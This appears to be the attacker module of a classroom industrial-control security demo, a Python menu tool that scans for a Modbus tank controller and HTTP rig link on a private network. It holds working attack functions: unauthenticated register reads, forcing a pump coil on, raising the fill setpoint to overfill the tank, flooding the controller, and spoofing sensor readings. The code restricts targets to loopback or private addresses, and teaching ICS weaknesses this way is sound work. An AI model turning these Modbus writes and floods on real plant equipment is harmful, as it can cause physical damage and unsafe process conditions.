"""The hacker laptop: find the control system on the network and attack it, from a simple menu.

Two-laptop demo (same Wi-Fi):
    Control laptop:  python "FAULT OR ATTACK.py" --admin --modbus        (add --rig for the live rig)
    Hacker laptop:   python "FAULT OR ATTACK.py" --hacker 192.168.1.50   (the control laptop's Wi-Fi IP)

One laptop (practice): start the console, then  python "FAULT OR ATTACK.py" --hacker   (targets 127.0.0.1).

What it can do:
    Recon   find which control systems answer, and read the tank PLC (Modbus has no login)
    Modbus  force the pump ON, overfill the tank, flood the PLC   (needs the control laptop on --modbus)
    Rig     send a spoofed sensor reading                         (needs the control laptop on --rig)

Safety: the target must be this laptop (127.x.x.x) or a private-LAN address (your own Wi-Fi). Public internet
addresses are refused. Modbus and the rig link have no login by design; that is the weakness the demo shows,
not a licence to touch any system but your own control laptop, on a network you own.
"""

from __future__ import annotations

import http.client
import json

from .modbus import protocol as mb
from .modbus.attacker import _flood, _is_loopback, allowed_target
from .modbus.lab import LOOPBACK_ATTACKER

MODBUS_PORT = 5020
DECOY_PORT = 5021
RIG_PORT = 8810
ACTIONS = ("probe", "read", "pump-on", "pump-off", "overfill", "reset-fill", "flood", "spoof", "auto")


def _source_for(host: str) -> str | None:
    """On one laptop, come from 127.0.0.66 so the control system sees a different machine. Across the network the
    OS uses this laptop's own address."""
    return LOOPBACK_ATTACKER if _is_loopback(host) else None


def _check(host: str) -> None:
    if not allowed_target(host):
        raise ValueError(f"Refusing to attack {host!r}: give this laptop (127.x.x.x) or a private-LAN address "
                         "(e.g. 192.168.1.50). Public internet addresses are refused. Attack only your own control "
                         "laptop, on a network you own.")


# --- recon -----------------------------------------------------------------------
def _modbus_up(host: str, port: int, source_ip: str | None) -> bool:
    try:
        with mb.Client(host, port, source_ip, timeout=1.5) as c:
            c.read_input(0, 1)
        return True
    except OSError:
        return False


def _rig_up(host: str, port: int) -> bool:
    try:
        conn = http.client.HTTPConnection(host, port, timeout=1.5)
        conn.request("GET", "/rig")
        ok = conn.getresponse().status == 200
        conn.close()
        return ok
    except OSError:
        return False


def probe(host: str, say=print, modbus_port: int = MODBUS_PORT, decoy_port: int | None = None,
          rig_port: int = RIG_PORT) -> dict:
    _check(host)
    if decoy_port is None:
        decoy_port = modbus_port + 1
    src = _source_for(host)
    say(f"Looking for control systems on {host} ...")
    found = {"modbus": _modbus_up(host, modbus_port, src), "decoy": _modbus_up(host, decoy_port, src),
             "rig": _rig_up(host, rig_port)}
    say(f"  tank PLC (Modbus {modbus_port}): {'FOUND, no login needed' if found['modbus'] else 'no answer'}")
    say(f"  decoy PLC (Modbus {decoy_port}): {'answered (contacting it tips off the console)' if found['decoy'] else 'no answer'}")
    say(f"  rig link (HTTP {rig_port}):     {'FOUND' if found['rig'] else 'no answer'}")
    if not any(found.values()):
        say("Nothing answered. Check the control laptop is running and on the same Wi-Fi, and the IP is right.")
    return found


def read_plc(host: str, port: int, say=print) -> None:
    src = _source_for(host)
    with mb.Client(host, port, src) as c:
        regs = c.read_input(0, 4)
        bits = c.read_discrete(0, 5)
        fill = c.read_holding(0)[0] / 10
    lvl = lambda r: "no reading" if r == mb.NO_READING else f"{r / 10:.1f} %"   # noqa: E731
    say(f"  level {lvl(regs[0])} | backup {lvl(regs[1])} | pump {'ON' if bits[0] else 'OFF'} | stops at {fill:.1f} %")
    say("  (we read all of that with no password: Modbus trusts anyone who can reach it.)")


# --- attacks ---------------------------------------------------------------------
def set_pump(host: str, port: int, on: bool, say=print) -> None:
    with mb.Client(host, port, _source_for(host)) as c:
        c.write_coil(0, on)
    if on:
        say("Forced the pump ON (coil 0 = 1). The controller still thinks it is OFF, so the tank keeps filling.")
    else:
        say("Released the pump (coil 0 = 0). It returns to the controller.")


def overfill(host: str, port: int, level: float = 98.0, say=print) -> None:
    with mb.Client(host, port, _source_for(host)) as c:
        c.write_register(0, int(level * 10))
    say(f"Raised the fill setpoint to {level:.0f} % (holding register 0). The controller obeys and nearly overfills.")


def reset_fill(host: str, port: int, level: float = 60.0, say=print) -> None:
    with mb.Client(host, port, _source_for(host)) as c:
        c.write_register(0, int(level * 10))
    say(f"Put the fill setpoint back to {level:.0f} %.")


def flood(host: str, port: int, seconds: float = 20.0, say=print) -> None:
    _flood(host, port, _source_for(host), seconds, say)


def spoof_rig(host: str, level: float = 20.0, rig_port: int = RIG_PORT, say=print) -> None:
    """Send a fake sensor reading to the rig link, pretending the tank is at `level`."""
    src = _source_for(host)
    conn = http.client.HTTPConnection(host, rig_port, timeout=5, source_address=(src, 0) if src else None)
    try:
        conn.request("POST", "/rig", json.dumps({"level": level}), {"Content-Type": "application/json"})
        resp = conn.getresponse()
        data = json.loads(resp.read() or b"{}")
    finally:
        conn.close()
    if resp.status == 200 and data.get("ok"):
        say(f"The console ACCEPTED a fake level of {level:.0f} % (we were the first/only sender for this run).")
    else:
        say(f"The console REFUSED the fake reading ({data.get('error', '?')}): we are not the trusted rig, so it "
            "now counts us as an intruder writing to the plant, and raises ATTACK.")


def auto_demo(host: str, say=print, modbus_port: int = MODBUS_PORT, rig_port: int = RIG_PORT,
              hold: float = 15.0) -> None:
    say("=== Automatic attack demo ===")
    found = probe(host, say, modbus_port=modbus_port, rig_port=rig_port)
    if found["modbus"]:
        say("\n1) Read the plant:")
        read_plc(host, modbus_port, say)
        say("\n2) Force the pump on and hold it:")
        set_pump(host, modbus_port, True, say)
        import time
        time.sleep(hold)
        set_pump(host, modbus_port, False, say)
    if found["rig"]:
        say("\n3) Spoof a sensor reading on the rig link:")
        spoof_rig(host, 20.0, rig_port, say)
    say("\nWatch the control laptop: it should be showing ATTACK.")


def do(action: str, host: str, say=print, modbus_port: int = MODBUS_PORT, decoy_port: int | None = None,
       rig_port: int = RIG_PORT, level: float = 98.0, seconds: float = 20.0) -> None:
    """Run one action and return. Used by the menu, by --hacker ... --do, and by the tests."""
    _check(host)
    if decoy_port is None:
        decoy_port = modbus_port + 1
    if action == "probe":
        probe(host, say, modbus_port, decoy_port, rig_port)
    elif action == "read":
        read_plc(host, modbus_port, say)
    elif action == "pump-on":
        set_pump(host, modbus_port, True, say)
    elif action == "pump-off":
        set_pump(host, modbus_port, False, say)
    elif action == "overfill":
        overfill(host, modbus_port, level, say)
    elif action == "reset-fill":
        reset_fill(host, modbus_port, say=say)
    elif action == "flood":
        flood(host, modbus_port, seconds, say)
    elif action == "spoof":
        spoof_rig(host, min(level, 25.0), rig_port, say)
    elif action == "auto":
        auto_demo(host, say, modbus_port, rig_port)
    else:
        raise ValueError(f"Unknown action {action!r}. Choose from {list(ACTIONS)}")


# --- interactive menu ------------------------------------------------------------
_MENU = """
============== HACKER CONSOLE ==============
 Target control system: {host}

 Recon
   1) Find the control systems (scan)
   2) Read the tank PLC

 Modbus attacks (control laptop on --modbus)
   3) Force the pump ON
   4) Release the pump
   5) Overfill the tank (setpoint 98%)
   6) Put the setpoint back
   7) Flood the PLC (20 s)

 Rig attack (control laptop on --rig)
   8) Send a spoofed sensor reading

   9) Run the whole attack demo
   0) Quit
===========================================
Choose: """

_CHOICES = {"1": "probe", "2": "read", "3": "pump-on", "4": "pump-off", "5": "overfill",
            "6": "reset-fill", "7": "flood", "8": "spoof", "9": "auto"}


def menu(host: str = "127.0.0.1", say=print, ask=input, modbus_port: int = MODBUS_PORT,
         decoy_port: int | None = None, rig_port: int = RIG_PORT) -> None:
    _check(host)
    if decoy_port is None:
        decoy_port = modbus_port + 1
    say(f"Hacker console ready. Target: {host}")
    say("Only ever point this at your own control laptop, on a network you own.")
    while True:
        try:
            choice = ask(_MENU.format(host=host)).strip()
        except (EOFError, KeyboardInterrupt):
            say("\nBye.")
            return
        if choice == "0":
            say("Bye.")
            return
        action = _CHOICES.get(choice)
        if action is None:
            say("  Pick a number from the menu.")
            continue
        try:
            do(action, host, say, modbus_port, decoy_port, rig_port)
        except (OSError, ValueError) as e:
            say(f"  That didn't work: {e}")
